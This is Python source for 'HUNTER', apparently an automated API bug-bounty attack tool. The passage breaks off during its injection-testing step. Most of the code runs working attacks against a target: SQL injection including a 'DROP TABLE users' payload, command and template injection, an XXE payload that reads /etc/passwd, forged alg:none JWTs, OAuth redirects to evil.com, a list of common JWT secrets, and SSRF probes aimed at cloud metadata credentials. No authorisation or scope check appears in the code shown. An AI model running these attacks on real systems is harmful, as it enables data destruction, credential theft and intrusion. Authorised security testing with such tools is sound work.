"""
HUNTER — API Security Bug Bounty Platform
Full local-first recon for REST, GraphQL, and SOAP API targets covering 15 ordered steps.
"""

import json
import os
import re
import tempfile
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Any
from urllib.parse import urljoin, urlparse

import requests

from core.logger import c, log, section
from core.utils import (
    _cmd_exists,
    _run,
    _run_json,
    _tmp_write,
    extract_domain,
    slugify,
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

API_PATHS = [
    # ── Versioned API roots ──────────────────────────────────────────────
    "/api/v1/", "/api/v2/", "/api/v3/", "/api/v4/", "/api/",
    "/v1/", "/v2/", "/v3/", "/v4/", "/v0/",
    "/api/beta/", "/api/alpha/", "/api/legacy/", "/api/old/", "/api/internal/",
    "/rest/v1/", "/rest/v2/", "/rest/",
    # ── Common CRUD endpoints ────────────────────────────────────────────
    "/api/users", "/api/user", "/api/admin", "/api/login", "/api/register",
    "/api/products", "/api/orders", "/api/items", "/api/me", "/api/self",
    "/api/profile", "/api/config", "/api/settings", "/api/keys", "/api/token",
    "/api/v1/users", "/api/v1/user", "/api/v1/profile", "/api/v1/me",
    "/api/v1/admin", "/api/v1/settings", "/api/v1/config", "/api/v1/keys",
    "/api/v2/users", "/api/v2/user", "/api/v2/profile", "/api/v2/me",
    # ── Threat intelligence API paths (Recorded Future + generic TI) ────
    "/v2/alert", "/v2/alert/rule", "/v2/entity", "/v2/search",
    "/v2/user", "/v2/organisation", "/v2/organization", "/v2/watchlist",
    "/v2/playbook", "/v2/fusion", "/v2/triage", "/v2/sandbox",
    "/v2/malware", "/v2/vulnerability", "/v2/risk", "/v2/report",
    "/v2/analyst-note", "/v2/soar", "/v2/incident", "/v2/ioc",
    "/v2/threat-actor", "/v2/campaign", "/v2/indicator",
    "/v1/alert", "/v1/entity", "/v1/search", "/v1/user", "/v1/report",
    "/v1/ioc", "/v1/indicator", "/v1/threat", "/v1/intel",
    "/intel/v1/", "/intel/v2/", "/threat/v1/",
    # ── Authentication & OAuth ───────────────────────────────────────────
    "/auth", "/auth/token", "/auth/login", "/auth/logout",
    "/auth/refresh", "/auth/me", "/auth/password", "/auth/reset",
    "/auth/register", "/auth/verify", "/auth/2fa",
    "/oauth/token", "/oauth/authorize", "/oauth2/token", "/oauth2/authorize",
    "/oauth2/userinfo", "/connect/token", "/connect/userinfo",
    "/token", "/token/refresh", "/token/revoke",
    "/session", "/sessions", "/login", "/logout",
    "/.well-known/openid-configuration",
    "/.well-known/oauth-authorization-server",
    "/.well-known/jwks.json",
    # ── Admin & management ───────────────────────────────────────────────
    "/admin", "/admin/users", "/admin/config", "/admin/logs",
    "/admin/metrics", "/admin/settings", "/admin/debug",
    "/management", "/management/health", "/management/info",
    "/management/metrics", "/management/env",
    "/internal", "/internal/users", "/internal/config", "/internal/health",
    "/superadmin", "/dashboard", "/console",
    # ── Debug / health / info ────────────────────────────────────────────
    "/health", "/healthz", "/health/check", "/health/live", "/health/ready",
    "/metrics", "/prometheus/metrics", "/stats", "/status",
    "/ping", "/version", "/info", "/server-info",
    "/debug", "/_debug", "/_status", "/_health", "/_info",
    "/actuator", "/actuator/env", "/actuator/health", "/actuator/info",
    "/actuator/mappings", "/actuator/beans", "/actuator/heapdump",
    "/actuator/httptrace", "/actuator/loggers", "/actuator/threaddump",
    "/env", "/heapdump", "/trace",
    # ── API documentation ────────────────────────────────────────────────
    "/swagger.json", "/swagger.yaml", "/swagger/v1/swagger.json",
    "/swagger-ui.html", "/swagger-ui/", "/swagger/index.html",
    "/openapi.json", "/openapi.yaml", "/openapi/v1/openapi.json",
    "/api-docs", "/api-docs.json", "/api-docs.yaml",
    "/v1/docs", "/v2/docs", "/docs", "/redoc",
    "/api/swagger.json", "/api/openapi.json", "/api/v1/swagger.json",
    "/api/v2/openapi.yaml", "/postman.json", "/collection.json",
    # ── GraphQL ──────────────────────────────────────────────────────────
    "/graphql", "/graphiql", "/graphql/console", "/graphql/playground",
    "/api/graphql", "/query", "/gql",
    # ── SOAP / gRPC / legacy ─────────────────────────────────────────────
    "/soap", "/wsdl", "/service.wsdl", "/api.wsdl",
    # ── Export / import / backup ─────────────────────────────────────────
    "/export", "/download", "/backup", "/dump", "/report",
    "/api/export", "/api/download", "/api/v1/export",
    "/import", "/upload", "/api/upload", "/api/import",
    # ── Webhooks / integrations ───────────────────────────────────────────
    "/webhook", "/webhooks", "/callback", "/integration", "/integrations",
    "/hooks", "/api/webhooks", "/api/v1/webhooks",
    # ── Mobile / app ─────────────────────────────────────────────────────
    "/mobile/api/", "/app/api/", "/ios/api/", "/android/api/",
    "/mobile/v1/", "/app/v1/",
    # ── Dev / staging / test ─────────────────────────────────────────────
    "/api-test/", "/api-dev/", "/api-staging/",
    "/test", "/dev", "/staging", "/sandbox",
]

SECURITY_HEADERS = [
    "Strict-Transport-Security",
    "Content-Security-Policy",
    "X-Frame-Options",
    "X-Content-Type-Options",
    "Referrer-Policy",
    "Permissions-Policy",
    "X-XSS-Protection",
]

RATE_LIMIT_HEADERS = [
    "X-RateLimit-Limit",
    "X-RateLimit-Remaining",
    "X-RateLimit-Reset",
    "X-Rate-Limit-Limit",
    "X-Rate-Limit-Remaining",
    "Retry-After",
    "RateLimit-Limit",
    "RateLimit-Remaining",
    "RateLimit-Reset",
]

INJECTION_PAYLOADS = {
    "sqli":   ["'", "' OR '1'='1", "1 AND SLEEP(5)", "1; DROP TABLE users--", "1' AND '1'='1"],
    "nosqli": ['{"$gt":""}', '{"$where":"sleep(5000)"}', '{"$ne":"invalid"}', '{"$regex":".*"}'],
    "ssti":   ["{{7*7}}", "${7*7}", "#{7*7}", "<%= 7*7 %>", "{7*7}"],
    "cmdi":   ["; id", "| id", "&& id", "`id`", "$(id)", "; sleep 5"],
}

MASS_ASSIGN_FIELDS = [
    "isAdmin", "admin", "role", "roles", "premium", "verified",
    "active", "is_admin", "is_verified", "is_premium", "permissions",
    "superuser", "staff", "is_staff", "credit", "balance",
]

JWT_COMMON_SECRETS = [
    "secret", "password", "changeme", "default", "123456",
    "qwerty", "admin", "key", "jwt_secret", "your-256-bit-secret",
    "supersecretkey", "mysecretkey", "randomkey", "none",
]

REQUEST_TIMEOUT = 15

# Populated from opts["custom_headers"] at run_recon start — applies to every request
_AUTH_HEADERS: dict[str, str] = {}

GRAPHQL_INTROSPECTION_QUERY = '{"query":"{__schema{types{name kind description fields{name type{name kind}}}}}"}'
GRAPHQL_BATCH_TEST = '[{"query":"{__typename}"},{"query":"{__typename}"},{"query":"{__typename}"}]'
GRAPHQL_FIELD_SUGGEST = '{"query":"{__typ}"}'  # intentional typo to trigger suggestions

RATE_LIMIT_PROBE_COUNT = 20

# BFLA — admin/privileged endpoints to probe
BFLA_ADMIN_PATHS = [
    "/admin", "/api/admin", "/management", "/internal",
    "/api/v1/admin", "/users", "/api/users", "/api/config",
    "/api/settings", "/api/metrics", "/api/logs", "/api/debug", "/actuator",
]

# API version prefixes for versioning attack
API_VERSION_PREFIXES = ["/api/v1/", "/api/v0/", "/api/beta/", "/api/old/", "/api/legacy/"]

# SSRF payloads
SSRF_PAYLOADS = [
    "http://localhost/",
    "http://127.0.0.1/admin",
    "http://0.0.0.0/",
    "http://[::1]/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://127.0.0.1.nip.io/",
    "http://①②⑧.0.0.1/",   # unicode circled digits
    "http://2130706433/",                   # decimal IP for 127.0.0.1
    "http://0x7f.0x00.0x00.0x01/",         # hex IP
]

# File upload paths to probe
UPLOAD_PATHS = ["/upload", "/file", "/import", "/avatar", "/document", "/api/upload", "/api/file"]


# ---------------------------------------------------------------------------
# Helper: safe HTTP methods
# ---------------------------------------------------------------------------

def _http(method: str, url: str, **kwargs) -> requests.Response | None:
    kwargs.setdefault("timeout", REQUEST_TIMEOUT)
    kwargs.setdefault("verify", False)
    kwargs.setdefault("allow_redirects", True)
    # Merge auth/custom headers — caller headers take priority
    if _AUTH_HEADERS:
        merged = {**_AUTH_HEADERS, **kwargs.get("headers", {})}
        kwargs["headers"] = merged
    try:
        return requests.request(method, url, **kwargs)
    except Exception:
        return None


def _get(url: str, **kw)  -> requests.Response | None: return _http("GET",    url, **kw)
def _post(url: str, **kw) -> requests.Response | None: return _http("POST",   url, **kw)
def _put(url: str, **kw)  -> requests.Response | None: return _http("PUT",    url, **kw)
def _patch(url: str, **kw)-> requests.Response | None: return _http("PATCH",  url, **kw)
def _delete(url: str, **kw)-> requests.Response | None: return _http("DELETE", url, **kw)


def _base_url(url: str) -> str:
    p = urlparse(url)
    return f"{p.scheme}://{p.netloc}"


# ---------------------------------------------------------------------------
# Platform
# ---------------------------------------------------------------------------

class ApiPlatform:
    PLATFORM = "api"

    # ------------------------------------------------------------------ #
    #  run_recon                                                           #
    # ------------------------------------------------------------------ #

    def run_recon(self, target: str, opts: dict) -> dict:
        """Run all 15 API recon steps and return a structured findings dict."""
        import urllib3
        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

        # Apply custom auth headers globally for this run
        global _AUTH_HEADERS
        _AUTH_HEADERS = dict(opts.get("custom_headers", {}))
        if _AUTH_HEADERS:
            log(f"Custom headers active: {list(_AUTH_HEADERS.keys())}", level="ok")

        section(f"API RECON — {target}")

        domain = extract_domain(target)
        slug   = slugify(domain)

        if not target.startswith("http"):
            target = f"https://{domain}"

        recon: dict[str, Any] = {
            "target":            target,
            "domain":            domain,
            "slug":              slug,
            "valid":             False,
            "api_type":          [],          # REST, GraphQL, SOAP
            "discovered_endpoints": [],
            "graphql":           {},
            "auth_issues":       [],
            "jwt_issues":        [],
            "api_keys":          [],
            "idor_findings":     [],
            "injection_findings":[],
            "rate_limit":        {},
            "mass_assignment":   [],
            "verb_tampering":    [],
            "security_headers":  {},
            "cors_issues":       [],
            "error_leakage":     [],
            "nuclei_findings":   [],
            "robots_hints":      [],
            "bfla_findings":     [],
            "graphql_advanced":  {},
            "websocket_findings":[],
            "soap_grpc_findings":[],
            "deserialization_business": [],
            "file_upload_ssrf":  [],
            # Steps 15–25 (OWASP API Top 10 2023 extended)
            "jwt_advanced":      [],
            "oauth_findings":    [],
            "bopla_findings":    [],
            "api_key_findings":  [],
            "smuggling_findings":[],
            "type_confusion":    [],
            "redos_findings":    [],
            "business_logic":    [],
            "doc_exposure":      [],
            "inventory_findings":[],
            "ssrf_advanced":     [],
            "errors":            [],
        }

        # Step 0 — target validation
        recon = self._step0_validate(target, recon)
        if not recon["valid"]:
            log("Target validation failed — aborting recon", level="error")
            return recon

        # Step 1 — endpoint discovery
        recon = self._step1_endpoints(target, slug, recon)

        # Step 2 — GraphQL
        recon = self._step2_graphql(target, recon)

        # Step 3 — authentication analysis
        recon = self._step3_auth(recon)

        # Step 4 — IDOR/BOLA
        recon = self._step4_idor(recon)

        # Step 5 — injection testing
        recon = self._step5_injection(recon)

        # Step 6 — rate limiting + mass assignment
        recon = self._step6_rate_mass(recon)

        # Step 7 — security headers + CORS
        recon = self._step7_headers_cors(target, recon)

        # Step 8 — nuclei API scan
        recon = self._step8_nuclei(recon)

        # Step 9 — BFLA + API versioning
        recon = self._step9_bfla_versioning(target, recon)

        # Step 10 — extended GraphQL testing
        recon = self._step10_graphql_advanced(target, recon)

        # Step 11 — WebSocket security testing
        recon = self._step11_websocket(target, recon)

        # Step 12 — SOAP / gRPC
        recon = self._step12_soap_grpc(target, recon)

        # Step 13 — deserialization + business logic
        recon = self._step13_deserialization_business(target, recon)

        # Step 14 — file upload + extended SSRF
        recon = self._step14_file_upload_ssrf_extended(target, recon)

        # Step 15 — JWT advanced attacks
        recon = self._step15_jwt_advanced(target, recon)

        # Step 16 — OAuth 2.0 / OIDC attacks
        recon = self._step16_oauth(target, recon)

        # Step 17 — BOPLA / excessive data exposure
        recon = self._step17_bopla(recon)

        # Step 18 — API key / token security
        recon = self._step18_api_key_security(target, recon)

        # Step 19 — HTTP request smuggling indicators
        recon = self._step19_smuggling(target, recon)

        # Step 20 — type confusion + prototype pollution
        recon = self._step20_type_confusion(recon)

        # Step 21 — Regex DoS + resource exhaustion
        recon = self._step21_redos(recon)

        # Step 22 — business logic flaws
        recon = self._step22_business_logic(recon)

        # Step 23 — API documentation exposure
        recon = self._step23_doc_exposure(target, recon)

        # Step 24 — improper inventory management
        recon = self._step24_inventory(target, recon)

        # Step 25 — SSRF advanced
        recon = self._step25_ssrf_advanced(recon)

        log("API recon complete.", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 0 — Target validation                                         #
    # ------------------------------------------------------------------ #

    def _step0_validate(self, target: str, recon: dict) -> dict:
        section("[0/14] Target Validation")

        api_types: list[str] = []

        if _cmd_exists("httpx"):
            raw = _run_json(
                f"echo {target} | httpx -silent -json -status-code -title -tech-detect -content-length",
                timeout=30,
            )
            if raw:
                recon["valid"] = True
                obj = raw[0]
                techs = obj.get("technologies") or obj.get("tech", [])
                log(f"httpx: {obj.get('status-code')} — {obj.get('title', '')}", level="ok")
                tech_str = " ".join(str(t) for t in techs).lower()
                if "graphql" in tech_str:
                    api_types.append("GraphQL")
        else:
            log("httpx not found — probing with requests", level="warn")
            resp = _get(target)
            if resp:
                recon["valid"] = True
                ct = resp.headers.get("Content-Type", "")
                log(f"requests: {resp.status_code} Content-Type={ct}", level="ok")

        # Probe for API type by checking common endpoints
        checks = {
            "REST":    ["/api", "/api/v1", "/rest"],
            "GraphQL": ["/graphql", "/graphiql"],
            "SOAP":    ["/soap", "/wsdl", "/service.wsdl"],
        }
        base = _base_url(target)

        for api_type, paths in checks.items():
            for path in paths:
                resp = _get(base + path, timeout=8)
                if resp and resp.status_code not in (404, 400):
                    if api_type not in api_types:
                        api_types.append(api_type)
                    log(f"API type hint [{api_type}]: {base + path} → {resp.status_code}", level="ok")
                    break

        if not api_types:
            api_types.append("REST")
            log("API type defaulting to REST", level="info")

        recon["api_type"] = api_types
        recon["valid"]    = recon["valid"] or bool(api_types)
        return recon

    # ------------------------------------------------------------------ #
    #  Step 1 — Endpoint discovery                                        #
    # ------------------------------------------------------------------ #

    def _step1_endpoints(self, target: str, slug: str, recon: dict) -> dict:
        section("[1/14] Endpoint Discovery")

        base = _base_url(target)
        found: list[dict] = []

        # --- robots.txt / sitemap.xml ---
        for path in ("/robots.txt", "/sitemap.xml"):
            resp = _get(base + path, timeout=10)
            if resp and resp.status_code == 200:
                log(f"Found {path}", level="ok")
                # Extract paths from robots / sitemap
                for line in resp.text.splitlines():
                    line = line.strip()
                    if line.startswith("Disallow:") or line.startswith("Allow:"):
                        endpoint = line.split(":", 1)[1].strip()
                        recon["robots_hints"].append(endpoint)
                        found.append({"url": base + endpoint, "source": path, "status": None})
                    elif "<loc>" in line:
                        loc = re.search(r"<loc>(.*?)</loc>", line)
                        if loc:
                            found.append({"url": loc.group(1), "source": "sitemap", "status": None})

        # --- kiterunner ---
        if _cmd_exists("kr"):
            log(f"kiterunner scanning {target} …", level="info")
            raw = _run(
                f'kr scan "{target}" -w routes-small.kite --fail-status-codes 404,405 '
                f'--timeout 10 -x 10 -j 2>/dev/null || '
                f'kr scan "{target}" --wordlist /usr/share/kiterunner/routes-small.kite '
                f'--fail-status-codes 404,405 --timeout 10 -x 10 -j 2>/dev/null',
                timeout=300,
            )
            for line in raw.splitlines():
                try:
                    obj = json.loads(line.strip())
                    ep_url = obj.get("URL") or obj.get("url", "")
                    if ep_url:
                        found.append({"url": ep_url, "source": "kiterunner", "status": obj.get("StatusCode")})
                except Exception:
                    line = line.strip()
                    if line.startswith("http"):
                        found.append({"url": line, "source": "kiterunner", "status": None})
            log(f"kiterunner: {len(found)} endpoints", level="ok")
        else:
            log("kiterunner (kr) not found — skipping", level="warn")

        # --- ffuf ---
        if _cmd_exists("ffuf"):
            # Write built-in API wordlist
            api_words = [p.strip("/") for p in API_PATHS]
            fd, wl_path = tempfile.mkstemp(prefix="hunter_api_wl_", suffix=".txt")
            os.close(fd)
            with open(wl_path, "w") as fh:
                fh.write("\n".join(api_words))

            out_path = os.path.join(tempfile.gettempdir(), f"hunter_api_ffuf_{slug}.json")
            log(f"ffuf API wordlist on {base} …", level="info")
            _run(
                f'ffuf -u "{base}/FUZZ" -w "{wl_path}" '
                f'-mc 200,201,204,301,302,307,401,403,405 '
                f'-t 30 -timeout 10 -o "{out_path}" -of json -s',
                timeout=240,
            )
            if os.path.exists(out_path):
                try:
                    with open(out_path, "r", errors="replace") as fh:
                        data = json.load(fh)
                    for r in data.get("results", []):
                        found.append({"url": r.get("url"), "source": "ffuf", "status": r.get("status")})
                    log(f"ffuf: {len(data.get('results', []))} API paths found", level="ok")
                except Exception as e:
                    log(f"ffuf output parse error: {e}", level="warn")
                finally:
                    try:
                        os.remove(out_path)
                        os.remove(wl_path)
                    except Exception:
                        pass
        else:
            log("ffuf not found — probing API paths with requests", level="warn")
            def _probe(path):
                url = base + path
                resp = _get(url, timeout=8)
                if resp and resp.status_code not in (404,):
                    return {"url": url, "source": "requests", "status": resp.status_code}
                return None

            with ThreadPoolExecutor(max_workers=15) as pool:
                for result in pool.map(_probe, API_PATHS):
                    if result:
                        found.append(result)

        # Deduplicate
        seen: set[str] = set()
        unique: list[dict] = []
        for ep in found:
            u = ep.get("url", "")
            if u and u not in seen:
                seen.add(u)
                unique.append(ep)

        recon["discovered_endpoints"] = unique
        log(f"Total unique API endpoints: {len(unique)}", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 2 — GraphQL detection + enumeration                           #
    # ------------------------------------------------------------------ #

    def _step2_graphql(self, target: str, recon: dict) -> dict:
        section("[2/14] GraphQL Detection + Enumeration")

        base = _base_url(target)
        gql_results: dict[str, Any] = {
            "endpoints":      [],
            "introspection":  False,
            "schema_types":   [],
            "batch_attack":   False,
            "field_suggest":  False,
            "introspection_data": None,
        }

        # Find GraphQL endpoints from discovered endpoints + defaults
        gql_candidates = [
            ep["url"] for ep in recon["discovered_endpoints"]
            if ep.get("url") and any(k in ep["url"].lower() for k in ("graphql", "graphiql", "gql"))
        ]
        for path in ("/graphql", "/graphiql", "/api/graphql", "/query"):
            gql_candidates.append(base + path)

        gql_candidates = list(dict.fromkeys(gql_candidates))

        for gql_url in gql_candidates:
            # Test if GraphQL endpoint responds
            resp = _post(
                gql_url,
                json={"query": "{__typename}"},
                headers={"Content-Type": "application/json"},
                timeout=12,
            )
            if not resp or resp.status_code not in (200, 400, 500):
                continue

            gql_results["endpoints"].append(gql_url)
            log(f"GraphQL endpoint found: {gql_url}", level="ok")

            # Test introspection
            resp_intro = _post(
                gql_url,
                data=GRAPHQL_INTROSPECTION_QUERY,
                headers={"Content-Type": "application/json"},
                timeout=15,
            )
            if resp_intro and resp_intro.status_code == 200:
                try:
                    data = resp_intro.json()
                    if "data" in data and "__schema" in str(data):
                        gql_results["introspection"] = True
                        types = (
                            data.get("data", {})
                                .get("__schema", {})
                                .get("types", [])
                        )
                        gql_results["schema_types"] = [t.get("name") for t in types if t.get("name") and not t["name"].startswith("__")]
                        gql_results["introspection_data"] = data
                        log(f"GraphQL introspection ENABLED — {len(gql_results['schema_types'])} types", level="ok")
                except Exception:
                    pass

            # Batch query attack
            resp_batch = _post(
                gql_url,
                data=GRAPHQL_BATCH_TEST,
                headers={"Content-Type": "application/json"},
                timeout=12,
            )
            if resp_batch and resp_batch.status_code == 200:
                try:
                    batch_data = resp_batch.json()
                    if isinstance(batch_data, list) and len(batch_data) >= 3:
                        gql_results["batch_attack"] = True
                        log(f"GraphQL batch queries allowed: {gql_url}", level="ok")
                except Exception:
                    pass

            # Field suggestion check (send an intentional typo)
            resp_suggest = _post(
                gql_url,
                data=GRAPHQL_FIELD_SUGGEST,
                headers={"Content-Type": "application/json"},
                timeout=10,
            )
            if resp_suggest:
                body_lower = (resp_suggest.text or "").lower()
                if "did you mean" in body_lower or "suggestions" in body_lower or "similar" in body_lower:
                    gql_results["field_suggest"] = True
                    log(f"GraphQL field suggestions enabled: {gql_url}", level="ok")

        recon["graphql"] = gql_results
        if gql_results["endpoints"]:
            log(
                f"GraphQL summary: {len(gql_results['endpoints'])} endpoints, "
                f"introspection={gql_results['introspection']}, "
                f"batch={gql_results['batch_attack']}, "
                f"suggest={gql_results['field_suggest']}",
                level="ok",
            )
        else:
            log("No GraphQL endpoints found", level="info")

        return recon

    # ------------------------------------------------------------------ #
    #  Step 3 — Authentication analysis                                   #
    # ------------------------------------------------------------------ #

    def _step3_auth(self, recon: dict) -> dict:
        section("[3/14] Authentication Analysis")

        auth_issues: list[dict] = []
        jwt_issues:  list[dict] = []
        api_keys:    list[dict] = []

        jwt_re     = re.compile(r"eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+")
        api_key_re = re.compile(r"(?i)(api[_\-]?key|apikey|access[_\-]?token|bearer)[\"'\s:=]+([A-Za-z0-9_\-\.]{16,})")

        for ep in recon["discovered_endpoints"][:30]:
            url = ep.get("url", "")
            if not url:
                continue

            resp = _get(url, timeout=10)
            if not resp:
                continue

            body = resp.text or ""

            # JWT in response
            for match in jwt_re.finditer(body):
                token = match.group(0)
                # Decode header to check algorithm
                try:
                    import base64
                    header_b64 = token.split(".")[0]
                    # Pad
                    header_b64 += "=" * (-len(header_b64) % 4)
                    header_data = json.loads(base64.urlsafe_b64decode(header_b64))
                    alg = header_data.get("alg", "?")
                except Exception:
                    alg = "?"
                    header_data = {}

                jwt_issues.append({
                    "url":    url,
                    "token":  token[:60] + ("..." if len(token) > 60 else ""),
                    "alg":    alg,
                    "header": header_data,
                })
                log(f"JWT found: {url} (alg={alg})", level="ok")

                # Test alg:none
                if alg.lower() not in ("none", ""):
                    none_token = self._forge_jwt_none(token)
                    resp_none  = _get(url, headers={"Authorization": f"Bearer {none_token}"}, timeout=8)
                    if resp_none and resp_none.status_code in (200, 201):
                        jwt_issues[-1]["alg_none_bypass"] = True
                        auth_issues.append({
                            "type":    "JWT alg:none bypass",
                            "url":     url,
                            "detail":  f"Server accepted alg:none token with status {resp_none.status_code}",
                        })
                        log(f"JWT alg:none BYPASS: {url}", level="ok")
                break  # one JWT per endpoint

            # API keys in response
            for match in api_key_re.finditer(body):
                api_keys.append({"url": url, "key_hint": match.group(0)[:80]})
                log(f"API key exposed: {url}", level="ok")

            # API keys in headers
            for header_name in ("X-API-Key", "Authorization", "X-Auth-Token", "api_key"):
                val = resp.headers.get(header_name, "")
                if val:
                    api_keys.append({"url": url, "header": header_name, "value": val[:60]})

            # Missing authentication check
            auth_paths = [u for u in [url] if any(p in u for p in ("/admin", "/users", "/accounts", "/internal", "/private"))]
            for auth_url in auth_paths:
                resp_noauth = _get(auth_url, headers={"Authorization": ""}, timeout=8)
                if resp_noauth and resp_noauth.status_code in (200, 201):
                    auth_issues.append({
                        "type":   "Missing authentication",
                        "url":    auth_url,
                        "status": resp_noauth.status_code,
                        "detail": "Sensitive endpoint accessible without auth header",
                    })
                    log(f"Missing auth: {auth_url} → {resp_noauth.status_code}", level="ok")

        # OAuth misconfiguration checks
        base = _base_url(recon["target"])
        oauth_paths = ["/oauth/authorize", "/oauth2/authorize", "/auth/oauth"]
        for path in oauth_paths:
            url = base + path
            # Test open redirect in redirect_uri
            test_url = url + "?response_type=code&client_id=test&redirect_uri=https://evil.com"
            resp = _get(test_url, allow_redirects=False, timeout=8)
            if resp:
                location = resp.headers.get("Location", "")
                if "evil.com" in location:
                    auth_issues.append({
                        "type":   "OAuth open redirect in redirect_uri",
                        "url":    url,
                        "detail": f"Redirected to {location}",
                    })
                    log(f"OAuth open redirect: {url}", level="ok")

            # Test missing state parameter
            test_url_no_state = url + "?response_type=code&client_id=test&redirect_uri=" + base
            resp2 = _get(test_url_no_state, timeout=8)
            if resp2 and resp2.status_code not in (400, 403):
                auth_issues.append({
                    "type":   "OAuth missing state parameter",
                    "url":    url,
                    "detail": f"Endpoint returned {resp2.status_code} without state param — CSRF risk",
                })

        recon["auth_issues"] = auth_issues
        recon["jwt_issues"]  = jwt_issues
        recon["api_keys"]    = api_keys
        log(f"Auth analysis: {len(auth_issues)} issues, {len(jwt_issues)} JWTs, {len(api_keys)} keys", level="ok")
        return recon

    def _forge_jwt_none(self, token: str) -> str:
        """Forge a JWT with alg:none by stripping the signature."""
        try:
            import base64
            parts = token.split(".")
            if len(parts) != 3:
                return token
            # Replace header with alg:none
            new_header = base64.urlsafe_b64encode(
                json.dumps({"alg": "none", "typ": "JWT"}).encode()
            ).rstrip(b"=").decode()
            return f"{new_header}.{parts[1]}."
        except Exception:
            return token

    # ------------------------------------------------------------------ #
    #  Step 4 — IDOR / BOLA testing                                       #
    # ------------------------------------------------------------------ #

    def _step4_idor(self, recon: dict) -> dict:
        section("[4/14] IDOR / BOLA Testing")

        findings: list[dict] = []

        # Find endpoints with numeric IDs
        id_re      = re.compile(r"/(\d+)(?:/|$|\?)")
        uuid_re    = re.compile(r"/([0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12})(?:/|$|\?)", re.I)

        id_endpoints:   list[dict] = []
        uuid_endpoints: list[dict] = []

        for ep in recon["discovered_endpoints"]:
            url = ep.get("url", "")
            if id_re.search(url):
                id_endpoints.append(ep)
            if uuid_re.search(url):
                uuid_endpoints.append(ep)

        log(f"IDOR candidates: {len(id_endpoints)} numeric ID, {len(uuid_endpoints)} UUID endpoints", level="info")

        # Sequential ID enumeration on numeric ID endpoints
        for ep in id_endpoints[:10]:
            url = ep.get("url", "")
            match = id_re.search(url)
            if not match:
                continue
            original_id = int(match.group(1))
            original_resp = _get(url, timeout=8)
            if not original_resp or original_resp.status_code not in (200, 201):
                continue

            # Try adjacent IDs
            for test_id in range(max(1, original_id - 2), original_id + 3):
                if test_id == original_id:
                    continue
                test_url = url.replace(f"/{original_id}", f"/{test_id}", 1)
                resp = _get(test_url, timeout=8)
                if resp and resp.status_code in (200, 201) and len(resp.text) > 10:
                    findings.append({
                        "type":         "IDOR - Sequential ID",
                        "original_url": url,
                        "test_url":     test_url,
                        "test_id":      test_id,
                        "status":       resp.status_code,
                        "resp_len":     len(resp.text),
                    })
                    log(f"IDOR: {test_url} → {resp.status_code}", level="ok")
                    break

        # Zero / negative ID tests
        for ep in id_endpoints[:5]:
            url = ep.get("url", "")
            match = id_re.search(url)
            if not match:
                continue
            original_id = match.group(1)
            for test_val in ("0", "-1", "99999999"):
                test_url = url.replace(f"/{original_id}", f"/{test_val}", 1)
                resp = _get(test_url, timeout=8)
                if resp and resp.status_code in (200, 201):
                    findings.append({
                        "type":     "IDOR - Edge ID",
                        "url":      test_url,
                        "id_value": test_val,
                        "status":   resp.status_code,
                    })

        # UUID endpoint note
        if uuid_endpoints:
            findings.append({
                "type":   "UUID endpoints found — manual review needed",
                "count":  len(uuid_endpoints),
                "sample": [ep.get("url") for ep in uuid_endpoints[:5]],
            })

        recon["idor_findings"] = findings
        log(f"IDOR: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 5 — Injection testing                                         #
    # ------------------------------------------------------------------ #

    def _step5_injection(self, recon: dict) -> dict:
        section("[5/14] Injection Testing")

        findings: list[dict] = []

        endpoints_with_params = [
            ep for ep in recon["discovered_endpoints"]
            if ep.get("url") and ("?" in ep.get("url", "") or ep.get("status") in (200, 201))
        ][:20]

        # Also test any base live endpoint with injected params
        base = _base_url(recon["target"])
        test_endpoints = list(dict.fromkeys(
            [ep.get("url") for ep in endpoints_with_params if ep.get("url")] +
            [base + "/api/v1/users", base + "/api/v1/products", base + "/api/search"]
        ))[:20]

        # XXE payload
        xxe_payload = (
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
            '<root><data>&xxe;</data></root>'
        )

        for url in test_endpoints:
            parsed = urlparse(url)

            # SQL injection
            for payload in INJECTION_PAYLOADS["sqli"]:
                if parsed.query:
                    test_url = url + payload
                else:
                    test_url = url + f"?id={payload}"
                resp = _get(test_url, timeout=10)
                if resp:
                    body_l = resp.text.lower()
                    sqli_indicators = [
                        "sql syntax", "mysql_fetch", "you have an error in your sql",
                        "ora-01", "postgresql error", "warning: mysql", "unclosed quotation",
                        "syntax error", "sqlite_error", "mssql",
                    ]
                    if any(ind in body_l for ind in sqli_indicators):
                        findings.append({
                            "type":    "SQLi",
                            "url":     test_url,
                            "payload": payload,
                            "detail":  "SQL error in response",
                        })
                        log(f"SQLi: {test_url}", level="ok")
                        break

                # Time-based blind SQLi
                if payload == "1 AND SLEEP(5)":
                    t0 = time.time()
                    _get(test_url, timeout=12)
                    elapsed = time.time() - t0
                    if elapsed >= 4.5:
                        findings.append({
                            "type":    "SQLi - Time Based",
                            "url":     test_url,
                            "payload": payload,
                            "elapsed": elapsed,
                        })
                        log(f"SQLi time-based: {test_url} ({elapsed:.1f}s delay)", level="ok")

            # NoSQL injection
            for payload in INJECTION_PAYLOADS["nosqli"]:
                resp = _post(
                    url,
                    json={"username": payload, "password": payload},
                    headers={"Content-Type": "application/json"},
                    timeout=10,
                )
                if resp and resp.status_code in (200, 201):
                    try:
                        data = resp.json()
                        if data and "token" in str(data).lower() or "session" in str(data).lower():
                            findings.append({
                                "type":    "NoSQLi",
                                "url":     url,
                                "payload": payload,
                                "detail":  "Possible auth bypass",
                            })
                            log(f"NoSQLi: {url}", level="ok")
                    except Exception:
                        pass

            # SSTI
            for payload in INJECTION_PAYLOADS["ssti"]:
                resp = _get(url + f"?name={payload}", timeout=8)
                if resp and "49" in resp.text:  # 7*7=49
                    findings.append({
                        "type":    "SSTI",
                        "url":     url + f"?name={payload}",
                        "payload": payload,
                        "detail":  "Evaluated expression found in response",
                    })
                    log(f"SSTI: {url}", level="ok")

